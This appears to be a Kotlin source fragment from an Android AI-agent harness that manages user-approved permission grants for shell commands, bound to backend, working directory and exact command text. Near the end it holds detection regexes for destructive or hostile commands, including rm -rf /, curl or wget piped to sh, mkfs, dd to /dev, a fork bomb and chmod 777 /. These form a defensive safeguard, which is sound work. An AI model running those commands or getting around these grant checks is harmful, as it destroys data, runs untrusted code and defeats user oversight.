                "$tool#access=$backend;cwd=${encodeCwd(normalizeCwd(cwd))};${normalizeCommand(command.orEmpty())}"
            } else {
                // For-this-run reuse still binds backend + cwd + the exact
                // command (SHA-256, not a 32-bit hashCode): approving
                // `rm x` as the app UID in the workspace root must not
                // pre-approve the same text as root or in another
                // directory later in the run.
                val digest = java.security.MessageDigest.getInstance("SHA-256").digest(
                    "${backend ?: "invalid:${access.orEmpty()}"}\n${normalizeCwd(cwd)}\n${command.orEmpty()}"
                        .toByteArray(Charsets.UTF_8))
                "$tool#once:" + digest.joinToString("") { "%02x".format(it) }
            }
        } else {
            tool
        }

    fun isGranted(
        tool: String,
        command: String?,
        allowed: Set<String>,
        access: String? = null,
        cwd: String? = null,
    ): Boolean {
        if (isShellTool(tool)) {
            // Exact reuse only: same backend, same cwd, same grantable text.
            return isGrantableCommand(command) && grantKey(tool, command, access, cwd) in allowed
        }
        // Mutating tools are remembered by exact arguments only (see
        // ExactArgumentGrants); a legacy name-only key must never match.
        if (ExactArgumentGrants.requiresExactArguments(tool)) return false
        // Other non-shell tools may still be remembered by name.
        return tool in allowed
    }

    /** Parsed current-format shell grant key, for display (see GrantLabel). */
    data class ShellGrantParts(val backend: String, val cwd: String, val command: String)

    /**
     * Backend, decoded cwd, and command inside a current-format shell grant
     * key, or null for legacy/malformed keys. Display parsing only; grant
     * matching still compares whole keys.
     */
    fun grantPartsOfKey(keySuffix: String): ShellGrantParts? {
        // access=<backend>;cwd=<encoded>;<command> — cwd is percent-encoded,
        // so the first two ';' are framing and the rest is the command
        // verbatim (a quoted ';' inside it survives the limit-3 split).
        val parts = keySuffix.split(';', limit = 3)
        if (parts.size != 3) return null
        val backend = parts[0].removePrefix("access=")
        if (backend == parts[0] || normalizeAccess(backend) != backend) return null
        if (!parts[1].startsWith("cwd=") || parts[1].length == 4) return null
        val command = parts[2].takeIf { it.isNotBlank() } ?: return null
        return ShellGrantParts(backend, decodeCwd(parts[1].removePrefix("cwd=")), command)
    }

    /** The command inside a current-format shell grant key, or null for legacy/malformed keys. */
    fun grantCommandOfKey(keySuffix: String): String? = grantPartsOfKey(keySuffix)?.command

    /** Inverse of [encodeCwd]: decode %XX escapes, leave anything else verbatim. */
    private fun decodeCwd(encoded: String): String = buildString {
        var i = 0
        while (i < encoded.length) {
            val hex = if (encoded[i] == '%' && i + 2 < encoded.length) {
                encoded.substring(i + 1, i + 3).toIntOrNull(16)
            } else null
            if (hex != null) {
                append(hex.toChar()); i += 3
            } else {
                append(encoded[i]); i++
            }
        }
    }

    private fun normalizeAccess(access: String?): String? =
        when (val normalized = access?.trim()?.lowercase().orEmpty()) {
            "", "auto" -> "auto"
            "shizuku", "root" -> normalized
            else -> null // unknown backend: never grantable, asks every time
        }

    private fun normalizeCwd(cwd: String?): String {
        var path = cwd?.trim().orEmpty()
        while (path.startsWith("./")) path = path.substring(2)
        if (path.length > 1) path = path.trimEnd('/')
        return path.ifEmpty { "." }
    }

    /** Percent-encode the characters that would break the key's `;`/`=` framing. */
    private fun encodeCwd(cwd: String): String = buildString {
        for (c in cwd) {
            when (c) {
                '%', ';', '=', '#', '\n', '\r' ->
                    append('%').append(c.code.toString(16).uppercase().padStart(2, '0'))
                else -> append(c)
            }
        }
    }

    fun commandOf(argumentsJson: String): String? = runCatching {
        val obj = kotlinx.serialization.json.Json.parseToJsonElement(argumentsJson).jsonObjectOrNull()
        obj?.get("command")?.let {
            (it as? kotlinx.serialization.json.JsonPrimitive)?.content
        }
    }.getOrNull()?.takeIf { it.isNotBlank() }

    private fun kotlinx.serialization.json.JsonElement.jsonObjectOrNull() =
        this as? kotlinx.serialization.json.JsonObject

    private fun isRmRoot(cmd: String): Boolean {
        if (!RM.containsMatchIn(cmd)) return false
        val recursive = RECURSIVE.containsMatchIn(cmd)
        val force = FORCE.containsMatchIn(cmd)
        val noPreserve = cmd.contains("--no-preserve-root")
        val rootTarget = ROOT_PATH.containsMatchIn(cmd)
        return ((recursive && force) || noPreserve) && (rootTarget || noPreserve)
    }

    private val CD_REGEX = Regex("""\bcd\s+([^\s;&|]+)""")
    private val ABS_PATH_REGEX = Regex("""/(?:storage|sdcard|data|etc|mnt|system|vendor|apex|dev|proc|sys|tmp)[A-Za-z0-9_.\-/]*""")
    private val TRAVERSAL_REGEX = Regex("""(?:\.\./|/\.\.|\b\.\.\b)""")
    private val TRAVERSAL_TOKEN_REGEX = Regex("""[^\s;&|'"]*\.\.[^\s;&|'"]*""")
    private val ANSI_C_REGEX = Regex("""\$'([^']*)'""")

    private val RM = Regex("""(^|[\s;&|])rm\b""")
    private val RECURSIVE = Regex("""(^|[\s])(-[a-zA-Z]*r[a-zA-Z]*|--recursive)\b""")
    private val FORCE = Regex("""(^|[\s])(-[a-zA-Z]*f[a-zA-Z]*|--force)\b""")
    private val ROOT_PATH = Regex("""(^|[\s])/(?:\*+)?(?:\s|$)""")
    private val PIPE_TO_SHELL = Regex("""\b(curl|wget)\b[\s\S]*\|\s*(ba)?sh\b""")
    private val MKFS = Regex("""(^|[\s;&|])mkfs(\.\w+)?\b""")
    private val DD_DEV = Regex("""(^|[\s;&|])dd\b[\s\S]*\bof=/dev/""")
    private val FORK_BOMB = Regex(""":\s*\(\s*\)\s*\{\s*:\s*\|\s*:\s*&\s*\}\s*;\s*:""")
    private val CHMOD_ROOT = Regex("""(^|[\s;&|])chmod\b[\s\S]*\b777\b[\s\S]*(^|[\s])/(\s|$)""")

    /**
     * Designated exec-capable scratch dir (Bug 2/3): /data/local/tmp cannot
     * hold the app-uid toolchain, so toolchains extracted by the shell go
     * here instead. This filesystem keeps POSIX exec bits and allows
     * symlinks, unlike the shared-storage workspace. The shell sandbox has
     * a deliberate carve-out for exactly this directory (and its app-private
     * mirror below); everything else outside the workspace stays blocked.
     */
    const val SCRATCH_TMP = "/data/local/tmp/androidharness-scratch"

    /** Commands that only read their arguments, or run a script they are given. cp is handled separately. */
    private val SKILL_READERS = setOf(
        "cat", "head", "tail", "ls", "stat", "file", "wc", "sort", "diff", "cmp", "less", "more", "tree", "du",
        "sha1sum", "sha256sum", "md5sum", "grep", "egrep", "fgrep", "rg", "xxd", "od", "readlink", "realpath",
        "test", "[", "find", "cp", "python", "python3", "node", "bash", "sh", "perl", "ruby",
    )
    private val FIND_ACTIONS = setOf("-delete", "-exec", "-execdir", "-ok", "-okdir", "-fprint", "-fprint0", "-fprintf", "-fls")

    /**
     * App-private scratch mirror for when SELinux denies the shell uid
     * /data/local/tmp access on newer builds: owned by this app's uid,
     * so the linker workaround still works on both package ids.
     */
    // Derived from the applicationId (com.androidharness.app2), never the
    // hardcoded upstream package: the upstream roots point at another
    // app's private storage and never match this app's scratch mirror.
    val SCRATCH_APPDATA =
        "/data/data/${com.androidharness.app.BuildConfig.APPLICATION_ID}/files/.harness-scratch"
    val SCRATCH_APPDATA_USER =
        "/data/user/0/${com.androidharness.app.BuildConfig.APPLICATION_ID}/files/.harness-scratch"

    /** Every exec-capable scratch root for this app. */
    val SCRATCH_ROOTS = listOf(SCRATCH_TMP, SCRATCH_APPDATA, SCRATCH_APPDATA_USER)
}

/** Installed skill and plugin folders, as canonical paths. The shell may read and run what is inside, never change it. */
class SkillFolders(folders: Collection<File>) {
    private val paths = folders.mapNotNull { runCatching { it.canonicalPath }.getOrNull() }.distinct()
    val isEmpty: Boolean get() = paths.isEmpty()
    fun contains(canonical: String): Boolean = paths.any { canonical == it || canonical.startsWith("$it/") }

    companion object { val NONE = SkillFolders(emptyList()) }
}
